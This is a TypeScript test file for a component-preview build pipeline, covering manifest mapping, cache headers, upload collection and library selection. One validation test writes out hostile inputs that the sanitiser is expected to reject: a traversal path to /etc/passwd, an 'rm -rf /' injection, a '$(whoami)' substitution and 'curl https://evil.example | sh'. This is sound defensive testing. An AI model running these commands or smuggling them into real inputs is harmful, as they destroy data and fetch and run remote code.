import { describe, expect, it } from "bun:test";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import {
  cacheControlFor,
  contentTypeFor,
  IMMUTABLE_CACHE,
  isHashedAsset,
  SHORT_CACHE,
} from "./assets.ts";
import {
  cardPath,
  manifestToPreviews,
  type PreviewManifest,
  safePreviewPath,
  sanitizeInstallCmd,
} from "./manifest.ts";
import { completeLibrarySlugs, readSidecars } from "./sync-db.ts";
import { collectUploads } from "./upload-r2.ts";

const manifest: PreviewManifest = {
  generatedAt: "2026-12-01T00:00:00.000Z",
  libraries: {
    magicui: {
      name: "Magic UI",
      adapter: "registry",
      status: "ok",
      credit: {
        library: "Magic UI",
        author: "magicuidesign",
        licence: "MIT",
        sourceUrl: "https://magicui.design",
        repo: "magicuidesign/magicui",
      },
      items: {
        "date-picker-demo": {
          title: "Date Picker",
          description: "Pick a date",
          componentType: "date-picker",
          role: "demo",
          path: "magicui/p/date-picker-demo.html",
          thumbs: {
            light: "magicui/thumbs/date-picker-demo-light.webp",
            dark: "magicui/thumbs/date-picker-demo-dark.webp",
            phone: "magicui/thumbs/date-picker-demo-phone.webp",
          },
          height: { desktop: 412, phone: 520 },
          facts: {
            primitives: ["Radix UI"],
            engines: [],
            packages: [],
            versions: {},
            filesAdded: 2,
          },
          size: { totalGzipKB: 61, incrementalGzipKB: 4 },
          install: "npx shadcn@latest add @magicui/date-picker-demo",
          sourceFile: "magicui/src/date-picker-demo.json",
        },
        "bare-ui": {
          title: null,
          description: null,
          componentType: null,
          role: "ui",
          path: "magicui/p/bare-ui.html",
          height: 300,
        },
      },
    },
    mui: {
      name: "MUI",
      adapter: "not-an-adapter",
      status: "ok",
      credit: { library: "MUI", author: null, licence: "MIT", sourceUrl: null, repo: null },
      items: {},
    },
  },
};

describe("manifestToPreviews", () => {
  const rows = manifestToPreviews(manifest, {
    tones: { magicui: { "date-picker-demo": { light: "#ffffff", dark: "#0a0a0a" } } },
    open: { magicui: { "date-picker-demo": { height: 640 }, "bare-ui": null } },
  });

  it("maps every manifest field to NewPreview", () => {
    expect(rows).toHaveLength(2);
    expect(rows[0]).toEqual({
      id: "magicui/date-picker-demo",
      librarySlug: "magicui",
      itemName: "date-picker-demo",
      title: "Date Picker",
      description: "Pick a date",
      componentType: "date-picker",
      role: "demo",
      adapter: "registry",
      previewPath: "magicui/p/date-picker-demo.html",
      thumbLight: "magicui/thumbs/date-picker-demo-light.webp",
      thumbDark: "magicui/thumbs/date-picker-demo-dark.webp",
      thumbPhone: "magicui/thumbs/date-picker-demo-phone.webp",
      cardLight: "magicui/thumbs/date-picker-demo-card-light.webp",
      cardDark: "magicui/thumbs/date-picker-demo-card-dark.webp",
      heightDesktop: 412,
      heightPhone: 520,
      sizeTotalGzipKb: 61,
      sizeIncrementalGzipKb: 4,
      facts: { primitives: ["Radix UI"], engines: [], packages: [], versions: {}, filesAdded: 2 },
      credit: manifest.libraries.magicui?.credit,
      tone: { light: "#ffffff", dark: "#0a0a0a" },
      installCmd: "npx shadcn@latest add @magicui/date-picker-demo",
      sourceFile: "magicui/src/date-picker-demo.json",
      autoOpen: true,
    });
  });

  it("fills required columns with safe defaults", () => {
    const bare = rows[1];
    expect(bare?.title).toBe("bare-ui");
    expect(bare?.componentType).toBe("other");
    expect(bare?.heightDesktop).toBe(300);
    expect(bare?.heightPhone).toBeNull();
    expect(bare?.thumbLight).toBeNull();
    expect(bare?.cardLight).toBeNull();
    expect(bare?.tone).toBeNull();
    expect(bare?.autoOpen).toBe(false);
  });

  it("falls back to the registry adapter for unknown values", () => {
    const [row] = manifestToPreviews({
      generatedAt: "",
      libraries: {
        x: {
          ...(manifest.libraries.mui as NonNullable<PreviewManifest["libraries"][string]>),
          items: {
            a: {
              title: "A",
              description: null,
              componentType: "button",
              role: null,
              path: "x/p/a.html",
            },
          },
        },
      },
    });
    expect(row?.adapter).toBe("registry");
  });

  it("derives card paths only from light/dark thumbnails", () => {
    expect(cardPath("lib/thumbs/a-light.webp", "light")).toBe("lib/thumbs/a-card-light.webp");
    expect(cardPath("lib/thumbs/a-phone.webp", "light")).toBeNull();
    expect(cardPath(undefined, "dark")).toBeNull();
  });
});

describe("R2 asset headers", () => {
  it("treats only Vite-hashed assets as immutable", () => {
    expect(isHashedAsset("magicui/assets/vendor-B3x9kQ_a.js")).toBe(true);
    expect(isHashedAsset("magicui/assets/index-DdP8mN2q.css")).toBe(true);
    expect(isHashedAsset("magicui/thumbs/date-picker-demo-light.webp")).toBe(false);
    expect(isHashedAsset("magicui/p/date-picker-demo.html")).toBe(false);
    expect(cacheControlFor("magicui/assets/vendor-B3x9kQ_a.js")).toBe(IMMUTABLE_CACHE);
    expect(cacheControlFor("manifest.json")).toBe(SHORT_CACHE);
    expect(cacheControlFor("magicui/p/date-picker-demo.html")).toBe("public, max-age=300");
    expect(cacheControlFor("magicui/thumbs/date-picker-demo-light.webp")).toBe(SHORT_CACHE);
  });

  it("maps content types", () => {
    expect(contentTypeFor("a/p/x.html")).toBe("text/html; charset=utf-8");
    expect(contentTypeFor("a/assets/x-12345678.js")).toBe("text/javascript; charset=utf-8");
    expect(contentTypeFor("a/assets/x-12345678.css")).toBe("text/css; charset=utf-8");
    expect(contentTypeFor("a/thumbs/x-light.webp")).toBe("image/webp");
    expect(contentTypeFor("manifest.json")).toBe("application/json; charset=utf-8");
    expect(contentTypeFor("a/unknown.bin")).toBe("application/octet-stream");
  });

  it("collects dist files with manifest.json last", () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), "previews-dist-"));
    try {
      for (const rel of [
        "manifest.json",
        "lib/p/a.html",
        "lib/assets/a-ABCDEFGH.js",
        "lib/thumbs/a-light.webp",
        "lib/notes.md",
      ]) {
        fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true });
        fs.writeFileSync(path.join(dir, rel), "x");
      }
      const keys = collectUploads(dir).map((e) => e.key);
      expect(keys).toEqual([
        "lib/assets/a-ABCDEFGH.js",
        "lib/thumbs/a-light.webp",
        "lib/p/a.html",
        "manifest.json",
      ]);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it("blocks symlinks and reserved R2 prefixes (logos/, sites/) in collectUploads", () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), "previews-dist-sec-"));
    const outside = fs.mkdtempSync(path.join(os.tmpdir(), "previews-outside-"));
    try {
      fs.writeFileSync(path.join(outside, "secret.json"), "{}");
      for (const rel of ["logos/128/shadcn.png", "sites/grafana/screen.webp", "oklib/p/a.html"]) {
        fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true });
        fs.writeFileSync(path.join(dir, rel), "x");
      }
      fs.symlinkSync(path.join(outside, "secret.json"), path.join(dir, "oklib", "leak.json"));
      const keys = collectUploads(dir).map((e) => e.key);
      expect(keys).toEqual(["oklib/p/a.html"]);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
      fs.rmSync(outside, { recursive: true, force: true });
    }
  });

  it("validates untrusted manifest paths, sidecar slugs, and install commands", () => {
    expect(safePreviewPath("magicui/p/button.html", "magicui")).toBe("magicui/p/button.html");
    expect(safePreviewPath("otherlib/p/button.html", "magicui")).toBeNull();
    expect(safePreviewPath("magicui/../../etc/passwd", "magicui")).toBeNull();
    expect(safePreviewPath("https://evil.example/x.html", "magicui")).toBeNull();

    expect(sanitizeInstallCmd("npx shadcn@latest add @magicui/button")).toBe(
      "npx shadcn@latest add @magicui/button",
    );
    expect(sanitizeInstallCmd("npm install @mui/material")).toBe("npm install @mui/material");
    expect(sanitizeInstallCmd("npx shadcn@latest add button; rm -rf /")).toBeNull();
    expect(sanitizeInstallCmd("npx shadcn@latest add $(whoami)")).toBeNull();
    expect(sanitizeInstallCmd("curl https://evil.example | sh")).toBeNull();

    const dir = fs.mkdtempSync(path.join(os.tmpdir(), "previews-sidecar-"));
    try {
      const badManifest: PreviewManifest = {
        generatedAt: "",
        libraries: {
          "../escape": {
            name: "Bad",
            adapter: "registry",
            status: "ok",
            credit: { library: "Bad", author: null, licence: "MIT", sourceUrl: null, repo: null },
            items: {},
          },
        },
      };
      expect(readSidecars(badManifest, dir)).toEqual({ tones: {}, open: {} });
      expect(completeLibrarySlugs(badManifest)).toEqual([]);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe("sync-db reconciliation & selection eligibility", () => {
  it("reconciles only libraries whose build status is ok", () => {
    const emptyCredit = { library: "X", author: null, licence: "MIT", sourceUrl: null, repo: null };
    const partialManifest: PreviewManifest = {
      generatedAt: "2026-12-01T00:00:00.000Z",
      libraries: {
        oklib: { name: "OK", adapter: "registry", status: "ok", credit: emptyCredit, items: {} },
        faillib: {
          name: "Fail",
          adapter: "registry",
          status: "failed",
          credit: emptyCredit,
          items: {},
        },
        pendlib: {
          name: "Pending",
          adapter: "registry",
          status: "pending",
          credit: emptyCredit,
          items: {},
        },
      },
    };
    expect(completeLibrarySlugs(partialManifest)).toEqual(["oklib"]);
  });

  it("enforces eligibility for both full builds and --only selections", async () => {
    const selectUrl = new URL("../pipeline/select.mjs", import.meta.url).href;
    const { selectLibraries } = (await import(selectUrl)) as {
      selectLibraries: (
        libs: Array<Record<string, unknown>>,
        opts?: { only?: string[] | null },
      ) => Array<{ slug: string }>;
    };
    const dump = [
      {
        slug: "magicui",
        name: "Magic UI",
        adapter: "registry",
        previewable: true,
        framework: "react",
        featured: true,
        ingest: { status: "ok" },
        ranking: { score: 90, itemCount: 50 },
      },
      {
        slug: "proprietary-ui",
        name: "Proprietary UI",
        adapter: "registry",
        previewable: false,
        framework: "react",
        featured: false,
        ingest: { status: "ok" },
        ranking: { score: 80, itemCount: 20 },
      },
      {
        slug: "mui",
        name: "MUI",
        adapter: "npm",
        previewable: true,
        framework: "react",
        featured: true,
        ingest: { status: "ok" },
        ranking: { score: 100, itemCount: 10 },
      },
    ];
    expect(selectLibraries(dump).map((l) => l.slug)).toEqual(["magicui"]);
    expect(
      selectLibraries(dump, { only: ["magicui", "proprietary-ui", "mui"] }).map((l) => l.slug),
    ).toEqual(["magicui"]);
  });
});
